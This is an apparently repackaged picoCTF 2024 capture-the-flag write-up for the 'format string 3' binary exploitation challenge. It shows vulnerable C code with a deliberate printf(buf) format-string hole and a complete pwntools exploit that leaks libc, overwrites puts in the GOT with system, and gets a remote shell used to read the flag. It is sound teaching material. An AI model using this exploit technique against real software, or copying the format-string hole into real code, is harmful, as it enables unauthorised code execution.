# format string 3

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-43FE616F14A6D9D1`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2024/Binary_Exploitation/format_string_3.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2024/Binary_Exploitation/format_string_3.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** picoCTF
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/449

## Concept

Challenge link: https://learn.cylabacademy.org/library/449

## Objective

Reproduce the documented solution for format string 3 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Analyse the C file
- Analyse the binary
- Write a Python solve script

## Tools

netcat, python, pwntools, checksec, strings, file

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/449

**Expected:** Level: Medium
Points: 300
Tags: picoCTF 2024, Binary Exploitation, format_string, browser_webshell_solvable
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: SkrubLawd

Description:
This program doesn't contain a win function. How can you win?

Download the binary here.
Download the source here.

Download libc here, download the interpreter here. 
Run the binary with these two files present in the same directory.

Connect with the challenge instance here:

nc rhea.picoctf.net 53085
 
Hints:
1. Is there any way to change what a function points to?

### analysis: Analyse the C file

As usual, we start by analysing the C source code. The program does the following: Disables the buffering of the three standard I/O streams in setup(). Prints a greeting followed by the address of the setvbuf-function in hello(). Reads 1024 bytes of data with fgets(). Prints the string /bin/sh with puts().

```c
#include 

#define MAX_STRINGS 32

char *normal_string = "/bin/sh";

void setup() {
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
}

void hello() {
    puts("Howdy gamers!");
    printf("Okay I'll be nice. Here's the address of setvbuf in libc: %p\n", &setvbuf);
}

int main() {
    char *all_strings[MAX_STRINGS] = {NULL};
    char buf[1024] = {'\0'};

    setup();
    hello();    

    fgets(buf, 1024, stdin);    
    printf(buf);

    puts(normal_string);

    return 0;
}
```

### analysis: Analyse the binary

We also check the ELF-binary And note the following: Partial RELRO: Partial RELRO means the GOT (Global Offset Table) is still writable after startup — only some ELF sections are made read-only, not the GOT itself. No PIE: The binary is compiled as a fixed, non-relocatable executable. The main binary's code (.data, .bss, .got, .plt and other segments) will always load at the same fixed addresses every single run but the stack, heap, and any dynamically loaded shared libraries (like libc) will st

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/Binary_Exploitation/format_string_3]
└─$ file format-string-3
format-string-3: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter ./ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, BuildID[sha1]=54e1c4048a725df868e9a10dc975a46e8d8e5e92, not stripped

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/Binary_Exploitation/format_string_3]
└─$ checksec --file=format-string-3
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified       Fortifiable     FILE
Partial RELRO   Canary found      NX enabled    No PIE          No RPATH   RW-RUNPATH   44 Symbols        No    0               2               format-string-3
```

### exploitation: Write a Python solve script

Next, we write a small Python script with the help of pwntools format string tools to implement this.

```python
#!/usr/bin/python

from pwn import *

SERVER = 'rhea.picoctf.net'
PORT = 53085

exe = context.binary = ELF('./format-string-3', checksec=False)

# Set output level (critical, error, warning, info, debug)
context.log_level = "warning"

def exec_fmt(payload):
    p = remote(SERVER, PORT)
    p.sendline(payload)
    return p.recvall()

# Get the offset automatically
autofmt = FmtStr(exec_fmt)
offset = autofmt.offset
print(f"Found offset: {offset}")

# Connect to server
io = remote(SERVER, PORT)  

# Get the libc base address
libc = ELF("./libc.so.6", checksec=False)
junk = io.recvuntil(b': 0x')
setvbuf_str = io.recvuntilS(b'\n', drop=True)
setvbuf_addr = int(setvbuf_str, 16)

print(f"Setvbuf address:   {hex(setvbuf_addr)}")
libc_addr = setvbuf_addr - libc.symbols['setvbuf']
print(f"Libc base address: {hex(libc_addr)}")

# Create payload to overwrite puts with system
sys_addr = libc.symbols['system'] + libc_addr
print(f"System address:    {hex(sys_addr)}")
puts_offset = exe.got['puts']
print(f"Puts offset: {hex(puts_offset)}")
payload = {puts_offset: sys_addr}

fmt_payload = fmtstr_payload(offset, payload)
print("Sending payload...")
io.sendline(fmt_payload)

# Get a shell
io.interactive()
```

### flag_recovery: Get the flag

Then we just run the script to get the flag For additional information, please see the references below.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/Binary_Exploitation/format_string_3]
└─$ ./solve.py
Found offset: 38
Setvbuf address:   0x71896f9143f0
Libc base address: 0x71896f89a000
System address:    0x71896f8e9760
Puts offset: 0x404018
Sending payload...
                                                                                               c              \x8bcc                            \x01        \x00aa\x18@@$
ls
Makefile
artifacts.tar.gz
flag.txt
format-string-3
format-string-3.c
ld-linux-x86-64.so.2
libc.so.6
metadata.json
profile
cat flag.txt
<REDACTED_FLAG>
quit
```

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2024/Binary_Exploitation/format_string_3.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2024/Binary_Exploitation/format_string_3.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
